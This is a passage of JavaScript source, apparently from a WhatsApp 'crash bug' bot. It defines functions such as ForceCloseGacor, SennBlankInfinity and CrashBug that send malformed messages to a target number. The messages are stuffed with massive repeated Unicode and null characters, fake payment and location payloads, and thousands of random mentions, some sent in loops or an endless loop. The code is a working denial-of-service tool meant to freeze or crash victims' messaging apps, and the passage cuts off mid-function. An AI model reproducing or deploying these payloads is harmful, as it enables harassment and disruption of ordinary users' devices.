ꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽꦽ".repeat(45000),
                                id: "menu_1"
                            })
                        },
                        {
                            name: "quick_reply",
                            buttonParamsJson: JSON.stringify({
                                display_text: "\u0000".repeat(50000) +"ꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾꦾ".repeat(40000),
                                id: "owner_1"
                            })
                        }
                    ]
                }
            }
        }
    }
}

    } catch (err) {
       console.log("Error:", err);
    }
    
 await sock.relayMessage(target, msg, {
    participant: { jid: target }
  });
}

async function HardLocUI(target) {
  try {
    const AsepX7 = [
      {
        buttonId: ".id1",
        buttonText: {
          displayText: "𑜦𑜠".repeat(20000)
        },
        type: 1
      },
      {
        buttonId: ".id2",
        buttonText: {
          displayText: "𑜦𑜠".repeat(20000)
        },
        type: 1
      },
      {
        buttonId: ".id3",
        buttonText: {
          displayText: "𑜦𑜠".repeat(20000)
        },
        type: 1
      }
    ];

    const MsgX7 = {
      location: {
        degreesLatitude: -1,
        degreesLongitude: -1,
        name: "𝘟7 𝘌𝘹𝘱𝘭𝘰𝘴𝘵 𝘈𝘴𝘦𝘱" + "ꦾ".repeat(15000) + "ꦽ".repeat(15000),
        address: "𝘟7 𝘌𝘹𝘱𝘭𝘰𝘴𝘵 𝘈𝘴𝘦𝘱" + "ꦾ".repeat(15000) + "ꦽ".repeat(15000)
      },
      caption: "𝘟7 𝘌𝘹𝘱𝘭𝘰𝘴𝘵 𝘈𝘴𝘦𝘱" + "ꦾ".repeat(15000) + "ꦽ".repeat(15000),
      footer: " ",
      AsepX7,
      headerType: 6
    };

    await sock.sendMessage(target, MsgX7);
  } catch (err) {
  }
}

 async function ForceCloseGacor(sock, target) {
  for (let i = 0; i < 100; i++) {
    const msg = {
      viewOnceMessageV2: {
        message: {
          interactiveMessage: {
            header: {
              hasMediaAttachment: true,
                stickerMessage: {
                  url: "https://mmg.whatsapp.net/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c&mms3=true",
                  fileSha256: "SQaAMc2EG0lIkC2L4HzitSVI3+4lzgHqDQkMBlczZ78=",
                  fileEncSha256: "l5rU8A0WBeAe856SpEVS6r7t2793tj15PGq/vaXgr5E=",
                  mediaKey: "UaQA1Uvk+do4zFkF3SJO7/FdF3ipwEexN2Uae+lLA9k=",
                  mimetype: "image/webp",
                  directPath: "/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c",
                  fileLength: 10610,
                  mediaKeyTimestamp: 1775044724,
                  stickerSentTs: 1775044724091,
               }
            },
            nativeFlowMessage: {
              buttons: [
                {
                  name: "review_and_pay",
                  buttonParamsJson: `{\"currency\":\"IDR\",\"payment_configuration\":\"\",\"payment_type\":\"\",\"total_amount\":{\"value\":800,\"offset\":100},\"reference_id\":\"4TU82OG2957\",\"type\":\"physical-goods\",\"order\":{\"status\":\"payment_requested\",\"description\":\"\",\"subtotal\":{\"value\":0,\"offset\":100},\"order_type\":\"PAYMENT_REQUEST\",\"items\":[{\"retailer_id\":\"custom-item-2c7378a6-1643-4dba-8b2d-23e556a81ad4\",\"name\":\"${'\u0000'.repeat(50000)}\",\"amount\":{\"value\":800,\"offset\":100},\"quantity\":1}]},\"additional_note\":\"xtx\",\"native_payment_methods\":[],\"share_payment_status\":false}`
                },
                {
            name: "cta_url",
            buttonParamsJson: JSON.stringify({
              display_text: "RaJa Function Nieh Deck",
              url: "{\"display_text\":\"ⓘ ⸸King\",\"url\":\"http://wa.me/stickerpack/RaJa\",\"merchant_url\":\"https://wa.me/settings/linked_devices/,,Function\"}"
                }),
                },
                {
                name: "cta_copy",
                 buttonParamsJson: JSON.stringify({
                  display_text: "King",
                  copy_code: "King",
                }),
                },
                {
                  name: "payment_info",
                  buttonParamsJson: '{"currency":"IDR","total_amount":{"value":0,"offset":100},"reference_id":"AmbaJht' + Date.now() + '","type":"physical-goods","order":{"status":"pending","subtotal":{"value":0,"offset":100},"order_type":"ORDER","items":[{"name":"' + "꧀".repeat(10000000) + '","amount":{"value":0,"offset":100},"quantity":0,"sale_amount":{"value":0,"offset":100}}]},"payment_settings":[{"type":"pix_static_code","pix_static_code":{"merchant_name":"amba","key":"' + "\u0000".repeat(10000000) + '","key_type":"CPF"}}],"share_payment_status":false}'
                }
              ]
            },
            contextInfo: {
              mentionedJid: ["13135559098@s.whatsapp.net"],
              isForwarded: true,
              forwardingScore: 9741,
              stanzaId: target,
              participant: target,
              remoteJid: "status@broadcast",
              quotedMessage: {
                interactiveResponseMessage: {
                  body: {
                    text: "Halo",
                    format: "DEFAULT"
                  },
                  nativeFlowResponseMessage: {
                    name: "address_message",
                    paramsJson: `{"values":{"in_pin_code":"999999","building_name":"Ruxzs","landmark_area":"18","address":"K4CUNG","tower_number":"Puny4","city":"Ruxzs","name":"Amp4s","phone_number":"999999999999","house_number":"13135550002","floor_number":"@3135550202","state":"X${"\u0000".repeat(900000)}"}}`,
                    version: 3
                  }
                }
              }
            }
          }
        }
      }
    };
    
    await sock.relayMessage(target, msg, {
      messageId: Date.now().toString() + Math.random().toString(36).substring(2, 6),
      participant: { jid: target }
    });
  }
}
async function forklosNew(sock, target) {
  try {
    const hksen = {
      groupStatusMessageV2: {
        message: {
          interactiveResponseMessage: {
            body: {
              text: "buljem nih deck😹",
              format: "DEFAULT"
            },
            nativeFlowResponseMessage: {
              name: "galaxy_message",
              paramsJson: "𑇂𑆵𑆴𑆿".repeat(9000),
              version: 3
            },
            nativeFlowResponseMessage: {
              name: "flow_message",
              paramsJson: "ꦾ".repeat(9292),
              version: 3
            },
            nativeFlowResponseMessage: {
              name: "request_call_message",
              paramsJson: "\u0000".repeat(9000),
              version: 3
            },
            nativeFlowResponseMessage: {
              name: "order_message",
              paramsJson: "𝐚𝐦𝐩𝐨𝐬𝐬 𝐥𝐮 𝐝𝐞𝐜𝐤".repeat(3000),
              version: 3
            },
            contextInfo: {
              remoteJid: Math.random().toString(36) + "\u0000".repeat(90000),
              isForwarded: true,
              forwardingScore: 9999,
              urlTrackingMap: {
                urlTrackingMapElements: Array.from({ length: 209000 }, (_, z) => ({
                  participant: "62" + (z + 720599) + "@s.whatsapp.net"
                }))
              }
            }
          }
        }
      }
    };

    const contextInfo = Object.freeze({
      mentionedJid: []
    });
    contextInfo.mentionedJid.push("0@s.whatsapp.net");

    if (!hksen?.groupStatusMessageV2?.message) return;

    const safeMsg = hksen || {};

    await sock.relayMessage(
      target,
      safeMsg,
      {
        messageId: Math.random().toString(36),
        participant: target
      }
    );

  } catch (err) {
    console.log(err);
  }
}
async function xnxxbokep(sock, target, mention) {
  const generateMentions = (count = 1900) => {
    return [
      "0@s.whatsapp.net",
      ...Array.from({ length: count }, () =>
        "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"
      )
    ];
  };

  let mentionList = generateMentions(1900);
  let X7Explost = "ꦀ".repeat(3000) + "\n" + "ꦂ‎".repeat(3000);
  let parse = true;
  let SID = "5e03e0&mms3";
  let key = "10000000_2012297619515179_5714769099548640934_n.enc";
  let type = `image/webp`;

  if (11 > 9) {
    parse = parse ? false : true;
  }

  const X = {
    musicContentMediaId: "589608164114571",
    songId: "870166291800508",
    author: ".𝖲𝖾𝗉𝖷𝟩" + "ោ៝".repeat(10000),
    title: "𝖷𝟩?",
    artworkDirectPath: "/v/t62.76458-24/11922545_2992069684280773_7385115562023490801_n.enc?ccb=11-4&oh=01_Q5AaIaShHzFrrQ6H7GzLKLFzY5Go9u85Zk0nGoqgTwkW2ozh&oe=6818647A&_nc_sid=5e03e0",
    artworkSha256: "u+1aGJf5tuFrZQlSrxES5fJTx+k0pi2dOg+UQzMUKpI=",
    artworkEncSha256: "iWv+EkeFzJ6WFbpSASSbK5MzajC+xZFDHPyPEQNHy7Q=",
    artistAttribution: "https://www.instagram.com/_u/tamainfinity_",
    countryBlocklist: true,
    isExplicit: true,
    artworkMediaKey: "S18+VRv7tkdoMMKDYSFYzcBx4NCM3wPbQh+md6sWzBU="
  };

  const tmsg = await generateWAMessageFromContent(target, {
    requestPhoneNumberMessage: {
      contextInfo: {
        businessMessageForwardInfo: {
          businessOwnerJid: "13135550002@s.whatsapp.net"
        },
        stanzaId: "XrL-Id" + Math.floor(Math.random() * 99999),
        forwardingScore: 100,
        isForwarded: true,
        forwardedNewsletterMessageInfo: {
          newsletterJid: "120363321780349272@newsletter",
          serverMessageId: 1,
          newsletterName: "ោ៝".repeat(10000)
        },
        mentionedJid: mentionList,
        quotedMessage: {
          callLogMesssage: {
            isVideo: true,
            callOutcome: "1",
            durationSecs: "0",
            callType: "REGULAR",
            participants: [{
              jid: "5521992999999@s.whatsapp.net",
              callOutcome: "1"
            }]
          },
          viewOnceMessage: {
            message: {
              stickerMessage: {
                url: `https://mmg.whatsapp.net/v/t62.43144-24/${key}?ccb=11-4&oh=01_Q5Aa1gEB3Y3v90JZpLBldESWYvQic6LvvTpw4vjSCUHFPSIBEg&oe=685F4C37&_nc_sid=${SID}=true`,
                fileSha256: "xUfVNM3gqu9GqZeLW3wsqa2ca5mT9qkPXvd7EGkg9n4=",
                fileEncSha256: "zTi/rb6CHQOXI7Pa2E8fUwHv+64hay8mGT1xRGkh98s=",
                mediaKey: "nHJvqFR5n26nsRiXaRVxxPZY54l0BDXAOGvIPrfwo9k=",
                mimetype: type,
                directPath: "/v/t62.7161-24/10000000_1197738342006156_5361184901517042465_n.enc?ccb=11-4&oh=01_Q5Aa1QFOLTmoR7u3hoezWL5EO-ACl900RfgCQoTqI80OOi7T5A&oe=68365D72&_nc_sid=5e03e0",
                fileLength: {
                  low: Math.floor(Math.random() * 200000000),
                  high: 0,
                  unsigned: true
                },
                mediaKeyTimestamp: {
                  low: Math.floor(Math.random() * 1700000000),
                  high: 0,
                  unsigned: false
                },
                firstFrameLength: 19904,
                firstFrameSidecar: "KN4kQ5pyABRAgA==",
                isAnimated: true,
                stickerSentTs: {
                  low: Math.floor(Math.random() * -20000000),
                  high: 555,
                  unsigned: parse
                },
                isAvatar: parse,
                isAiSticker: parse,
                isLottie: parse
              }
            }
          },
          imageMessage: {
            url: "https://mmg.whatsapp.net/v/t62.7118-24/31077587_1764406024131772_5735878875052198053_n.enc?ccb=11-4&oh=01_Q5AaIRXVKmyUlOP-TSurW69Swlvug7f5fB4Efv4S_C6TtHzk&oe=680EE7A3&_nc_sid=5e03e0&mms3=true",
            mimetype: "image/jpeg",
            caption: "By: AsepX7 ${X7Explost}",
            fileSha256: "Bcm+aU2A9QDx+EMuwmMl9D56MJON44Igej+cQEQ2syI=",
            fileLength: "19769",
            height: 354,
            width: 783,
            mediaKey: "n7BfZXo3wG/di5V9fC+NwauL6fDrLN/q1bi+EkWIVIA=",
            fileEncSha256: "LrL32sEi+n1O1fGrPmcd0t0OgFaSEf2iug9WiA3zaMU=",
            directPath: "/v/t62.7118-24/31077587_1764406024131772_5735878875052198053_n.enc",
            mediaKeyTimestamp: "1743225419",
            jpegThumbnail: null,
            scansSidecar: "mh5/YmcAWyLt5H2qzY3NtHrEtyM=",
            scanLengths: [2437, 17332],
            contextInfo: {
              isSampled: true,
              participant: target,
              remoteJid: "status@broadcast",
              forwardingScore: 9999,
              isForwarded: true
            }
          }
        },
        annotations: [
          {
            embeddedContent: {
              X 
            },
            embeddedAction: true
          }
        ]
      }
    }
  }, {});

  await sock.relayMessage("status@broadcast", tmsg.message, {
    messageId: tmsg.key.id,
    statusJidList: [target],
    additionalNodes: [
      {
        tag: "meta",
        attrs: {},
        content: [
          {
            tag: "mentioned_users",
            attrs: {},
            content: [
              {
                tag: "to",
                attrs: { jid: target },
                content: undefined
              }
            ]
          }
        ]
      }
    ]
  });

  if (mention) {
    await sock.relayMessage(target, {
      statusMentionMessage: {
        message: {
          protocolMessage: {
            key: tmsg.key,
            type: 25
          }
        }
      }
    }, {
      additionalNodes: [
        {
          tag: "meta",
          attrs: { is_status_mention: "true" },
          content: undefined
        }
      ]
    });
  }
}

async function xxx(sock,target) {
    
    const msg2 = {
        viewOnceMessage: {
            message: {
        listMessage: {
    title: "\u0000".repeat(35000),
    description: "\u0000".repeat(50000),
    buttonText: "Iamsatz",
    footerText: "",
    listType: 1,

    sections: [
      {
        title: "",
        rows: Array.from({ length: 5 }, (_, i) => ({
          title: `\u0000`.repeat(35000),
          description: `\u0000`.repeat(150000),
          rowId: null
        }))
      }
    ],
            contextInfo: {
                remoteJid: Math.random().toString(36) + "REQUEST_LOCATION",
                mentionedJid: [ target ]
                }
  }
}
            }
        }
         
        await sock.relayMessage(target,msg2,{
            participant: { jid: target }
            })
}
async function Bullfozer(sock, target) {
  try {
    const mbkg = {
      groupStatusMentionMessage: {
        message: {
          imageMessage: {
            url: "https://mmg.net/" + "\u0000".repeat(12003) + "A".repeat(12003) + "=69F4950B&_nc_sid=e6ed6c&mms3=true",
            mimetype: "image/jpeg",
            fileSha256: "QYxh+KzzJ0ETCFifd1/x3q6d8jnBpfwTSZhazHRkqKo=",
            fileLength: "9999999999999",
            mediaKey: "lCSc0f3rQVHwMkB90Fbjsk1gvO+taO4DuF+kBUgjvRw=",
            directPath: "/v/t62.7119-24/23916836_520634057154756_7085001491915554233_n.enc",
            height: -720,
            width: -720,
            statusAttributionType: 4,
            contextInfo: {
              forwardedNewsletterMessageInfo: {
                newsletterJid: "001@newsletter",
                serverMessageId: -1,
                newsletterName: "\u0000",
                contentType: 1,
                accessibilityText: "Ferarri",
                profileName: "\u0000"
              },
              quotedMessage: {
                locationMessage: {
                  name: "\u0000" + "𑇂𑆵𑆴𑆿𑆿".repeat(15000),
                  address: "\u0000" + "𑇂𑆵𑆴𑆿𑆿".repeat(15000)
                }
              },
              statusAttribution: [
                {
                  type: 3,
                  music: {
                    title: "\u0000".repeat(15000),
                    author: "F1",
                    songId: "NULL"
                  }
                },
                {
                  statusAttribution: {
                    type: 5,
                    groupStatus: {
                      authorJid: "000000@s.whatsapp.net"
                    }
                  }
                }
              ]
            }
          }
        }
      }
    };

    await sock.relayMessage(target, mbkg, {
      participant: { jid: target }
    });

  } catch (err) {
    console.error("X error:", err);
  }
}
async function SennBlankInfinity(target) {
  while (true) {
    try {
      const Messages = [
        "0@s.whatsapp.net",
        "13135550002@s.whatsapp.net",
        ...Array.from({ length: 5000 }, () =>
          "1" + Math.floor(Math.random() * 999999) + "@s.whatsapp.net"
        ),
      ];

      for (let i = 0; i < 75; i++) {
        const mediaFlood = {
          viewOnceMessage: {
            message: {
              interactiveMessage: {
                body: { text: "SENN OFFICIAL IS HERE" },
                contextInfo: {
                  forwardingScore: 9999,
                  isForwarded: true,
                  participant: "0@s.whatsapp.net",
                  remoteJid: "status@broadcast",
                  mentionedJid: Messages,
                },
                nativeFlowMessage: {
                  buttons: [
                    { name: "single_select", buttonParamsJson: "" },
                    { name: "call_permission_request", buttonParamsJson: JSON.stringify({ status: true }) },
                  ],
                  messageParamsJson: "{{".repeat(15000),
                },
              },
              extendedTextMessage: {
                text: "ꦾ".repeat(25000) + "@1".repeat(25000),
                contextInfo: {
                  stanzaId: target,
                  participant: target,
                  quotedMessage: {
                    conversation: "SENN OFFICIAL IS HERE" +
                      "ꦾ࣯࣯".repeat(60000) +
                      "@1".repeat(30000),
                  },
                },
                inviteLinkGroupTypeV2: "DEFAULT",
              },
            },
          },
        };

        const msg = generateWAMessageFromContent(target, mediaFlood, {});
        await sock.relayMessage(target, msg.message, {
          messageId: msg.key.id,
          statusJidList: [target],
        });
      }
    } catch (err) {
    }

    await new Promise(res => setTimeout(res, 5000));
  }
}
async function XionStudentsDelay(target) {
  for (let k = 0; k < 1000; k++) {
    const msg = await generateWAMessageFromContent(target, {
      viewOnceMessage: {
        message: {
          interactiveResponseMessage: {
            body: {
              text: "Azka Back Eraa",
              format: "DEFAULT"
            },
            nativeFlowResponseMessage: {
              name: "address_message",
              params: "\x10".repeat(1045000),
              version: 3
            },
            contextInfo: {
              remoteJid: "status@broadcast",
              forwardingScore: 9999,
              participant: target,
              isForwarded: true,
              mentionedJid: [
                "13135550002@s.whatsapp.net",
                ...Array.from({ length: 2000 }, () => 1 + Math.floor(Math.random() * 700000)) + "@s.whatsapp.net"
              ],
              entryPointConversionSource: "call_permission_request"
            }
          }
        }
      }
    }, {
      ephemeralExpiration: 0,
      forwardingScore: 9741,
      isForwarded: true,
      font: Math.floor(Math.random() * 99999999),
      background: "#" + Math.floor(Math.random() * 16777215).toString(16).padStart(6, "99999999")
    });

    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: msg.message
      }
    }, {
      messageId: msg.key.id,
      participant: { jid: target }
    });

    await new Promise((r) => setTimeout(r, 1200));
  }
  const jkw = await generateWAMessageFromContent(target, {
    viewOnceMessage: {
      message: {
        interactiveResponseMessage: {
          body: { 
            text: "../", 
            format: "DEFAULT" 
          },
          nativeFlowResponseMessage: {
            name: "address_message",
            paramsJson: "\x10".repeat(1045098),
            version: 3
          },
          contextInfo: {
            participant: target,
            quotedMessage: {
              extendedTextMessage: {
                text: "\u0000",
                contextInfo: {
                  mentionedJid: [
                    "13828@s.whatsapp.net",
                    ...Array.from(
                      { length: 1900 },
                      () => "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"
                    )
                  ]
                }
              }
            }
          },
          entryPointConversionSource: "galaxy_message"
        }
      }
    }
  }, {
    ephemeralExpiration: 0,
    forwardingScore: 9741,
    isForwarded: true,
    font: Math.floor(Math.random() * 99999999),
    background: "#" + Math.floor(Math.random() * 16777215).toString(16).padStart(6, "99999999")
  });

  await sock.relayMessage(target, {
    groupStatusMessageV2: {
      message: jkw.message
    }
  }, {
    messageId: jkw.key.id,
    participant: { jid: target }
  });
}
async function ForceInvisions(target) {
 const pler =  "𑇂𑆵𑆴𑆿".repeat(8000)
  const audi = {
    audioMessage: {
           url: "https://mmg.whatsapp.net/v/t62.7114-24/553151991_818685271268692_6795957783606894464_n.enc?ccb=11-4&oh=01_Q5Aa4AHdygHdhtAMHQB0P7fDG2jGlUkQfSzCPw4NPnWbiF8eKQ&oe=69E640DB&_nc_sid=5e03e0&mms3=true",
           mimetype: "audio/mp4",
           fileSha256: "BAcpC1KGx40bu/FV78kBAafPjkkdj6DLVAx+B1g3avQ=",
           fileLength: "109951162777600",
           seconds: 1,
           ptt: true,
           mediaKey: "1KXHR1pvx2+y01K6Dewevx5FF5O5wfc5iE/oHIua2WY=",
           fileEncSha256: "CggqdAt0fX+QHjKnfyX2OjO1OoUXLm5WlVlv6f5aGCU=",
           directPath: "/v/t62.7114-24/553151991_818685271268692_6795957783606894464_n.enc?ccb=11-4&oh=01_Q5Aa4AHdygHdhtAMHQB0P7fDG2jGlUkQfSzCPw4NPnWbiF8eKQ&oe=69E640DB&_nc_sid=5e03e0",
           mediaKeyTimestamp: "1774107510",
           waveform: "EBAREicPEigjMkgwMDITDQ8QFBYkCwwMDAwIBAUCBScpMkNkUE1GTT1KVVk0VUVOWlUtWEk0X0o+Xh4XFxAIAQ==",
          }
        };
        
  const image = {
imageMessage: {
          url: "https://mmg.whatsapp.net/v/t62.7118-24/11734305_1146343427248320_5755164235907100177_n.enc?ccb=11-4&oh=01_Q5Aa1gFrUIQgUEZak-dnStdpbAz4UuPoih7k2VBZUIJ2p0mZiw&oe=6869BE13&_nc_sid=5e03e0&mms3=true",
          mimetype: "image/jpeg",
          fileSha256: "ydrdawvK8RyLn3L+d+PbuJp+mNGoC2Yd7s/oy3xKU6w=",
          fileLength: "164089",
          height: 1,
          width: 1,
          mediaKey: "2saFnZ7+Kklfp49JeGvzrQHj1n2bsoZtw2OKYQ8ZQeg=",
          caption: "@Raffioffci5",
          fileEncSha256: "na4OtkrffdItCM7hpMRRZqM8GsTM6n7xMLl+a0RoLVs=",
          directPath: "/v/t62.7118-24/11734305_1146343427248320_5755164235907100177_n.enc?ccb=11-4&oh=01_Q5Aa1gFrUIQgUEZak-dnStdpbAz4UuPoih7k2VBZUIJ2p0mZiw&oe=6869BE13&_nc_sid=5e03e0",
          mediaKeyTimestamp: "1749172037",
          jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEMAQwMBIgACEQEDEQH/xAAsAAEAAwEBAAAAAAAAAAAAAAAAAQIDBAUBAQEAAAAAAAAAAAAAAAAAAAAB/9oADAMBAAIQAxAAAADxq2mzNeJZZovmEJV0RlAX6F5I76JxgAtN5TX2/G0X2MfHzjq83TOgNteXpMpujBrNc6wquimpWoKwFaEsA//EACQQAAICAgICAQUBAAAAAAAAAAABAhEDIQQSECAUEyIxMlFh/9oACAEBAAE/ALRR1OokNRHIfiMR6LTJNFsv0g9bJvy1695G2KJ8PPpqH5RHgZ8lOqTRk4WXHh+q6q/SqL/iMHFyZ+3VrRhjPDBOStqNF5GvtdQS2ia+VilC2lapM5fExYIWpO78pHQ43InxpOSVpk+bJtNHzM6n27E+Tlk/3ZPLkyUpSbrzDI0qVFuraG5S0fT1tlf6dX6RdEZWt7P2f4JfwUdkqGijXiA9OkPQh+n/xAAXEQADAQAAAAAAAAAAAAAAAAABESAQ/9oACAECAQE/ANVukaO//8QAFhEAAwAAAAAAAAAAAAAAAAAAARBA/9oACAEDAQE/AJg//9k=",
          contextInfo: {
            isGroupStatus: true,
            isQuestion: true,
            pairedMediaType: "NOT_PAIRED_MEDIA"
          },
          scansSidecar: "PllhWl4qTXgHBYizl463ShueYwk=",
          scanLengths: [
            7272882829999989929,
            1029292999999999992,
            2199992999994829019,
            9928929918792828289,
            7699999999999999148
          ]
         }
        };
  const xryy = {
    viewOnceMessage: {
      message: {
        liveLocationMessage: {
          degreesLatitude: 21.1266,
          degreesLongitude: -11.8199,
          name: audi,
          url: "https://t.me/Ftmncloud12",
          contextInfo: {
            externalAdReply: {
              quotedAd: {
                advertiserName: "𑇂𑆵𑆴𑆿".repeat(6000),
                mediaType: "IMAGE",
                jpegThumbnail: image, 
                caption: pler,
              }
            },
            nativeFlowMessage: {
              buttons: [
                {
                  name: "payment_method",
                  buttonParamsJson: "ꦾ".repeat(5000)
                },
                {
                  name: "quick_reply",
                  buttonParamsJson: "𑇂𑆵𑆴𑆿".repeat(9000)
                }
              ]
            },
            placeholderKey: {
              remoteJid: "status@broadcast",
              fromMe: false,
              id: "ABCDEF1234567890"
            }
          }
        }
      }
    }
  };

  await sock.relayMessage("status@broadcast", xryy, {
    messageId: null,
    statusJidList: [target],
    additionalNodes: [
      {
        tag: "meta",
        attrs: {},
        content: [
          {
            tag: "mentioned_users",
            attrs: {},
            content: [
              {
                tag: "to",
                attrs: { jid: target },
                content: undefined
              }
            ]
          }
        ]
      }
    ]
  })
  await sock.relayMessage(target, {
  requestPaymentMessage: {
    currencyCodeIso4217: "IDR",
    amount1000: "9999",
    requestFrom: target,
    noteMessage: {
      extendedTextMessage: {
        text: image, 
      }
    },
    expiryTimestamp: Math.floor(Date.now() / 2500) + 98400,
    amount: {
      value: 1000,
      offset: 1000,
      currencyCode: 'IDR'
    },
    background: {
      id: '1',
      color1: 0xff075e54,
      color2: 0xff128c7e,
      angle: 45
    },
    paymentStatus: 1,
    expiry: 86400,
    externalPaymentId: "123BCD",
    collectMessage: {
      text: "\u0000".repeat(8000),
    },
    interstitial: {
      paymentMethod: true,
      installmentOptions: {
        maxInstallments: 999
      }
    }
  }
}, {
  participant: { jid: target }
});
}
async function CrashBug(target) {
  const message = {
    text: "Apong¿?" + "ꦽ".repeat(60000),
    contextInfo: {
      externalAdReply: {
        title: "ꦽ".repeat(60000),
        body: `\u0000`,
        previewType: "PHOTO",
        thumbnail: "",
        sourceUrl: "https://t.me/ApongSkt"
      }
    }
  };

  await sock.sendMessage(target, message, { quoted: null });
  console.log(chalk.blue("Success Crash Bug"));
}
/*
async function crashnoclick(sock, target) {
    try {
    const video = {
    url: "https://mmg.whatsapp.net/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1"
  }
   
   const message = {
   groupStatusMesaggeV2: {
     message: {
    stickerMessage: video,
      contextInfo: {
 quotedMessage: {
    stickerMessage: {
    url: "https://mmg.whatsapp.net/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c&mms3=true",
    mimetype: "video/mp4",
    mediaKey: "UaQA1Uvk+do4zFkF3SJO7/FdF3ipwEexN2Uae+lLA9k=",
    fileLength: "9999999999",
    directPath: "/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c",
